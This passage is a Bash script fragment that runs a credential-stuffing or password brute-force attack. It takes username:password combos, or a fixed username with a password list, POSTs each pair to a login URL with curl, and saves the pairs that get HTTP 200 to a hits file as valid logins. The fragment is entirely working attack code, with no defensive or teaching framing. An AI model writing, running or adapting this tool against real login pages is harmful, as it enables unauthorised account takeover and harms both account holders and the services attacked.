USERNAME=""
MODE="combo"  # combo or single

worker() {
  line="$1"

  if [ "$MODE" == "single" ]; then
    user="$USERNAME"
    pass="$line"
  else
    user="${line%%:*}"
    pass="${line##*:}"
  fi

  if [[ -z "$user" || -z "$pass" ]]; then
    echo -e "\033[1;33m[!] Skipping bad format: $line\033[0m"
    return
  fi

  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "$URL" \
    -d "username=$user&password=$pass" \
    --max-time 5)

  if [ "$code" == "200" ]; then
    echo -e "\033[0;32m[+] VALID -> $user:$pass\033[0m"
    echo "$user:$pass" >> hits.txt
  else
    echo -e "\033[0;31m[-] INVALID -> $user:$pass\033[0m"
  fi
}
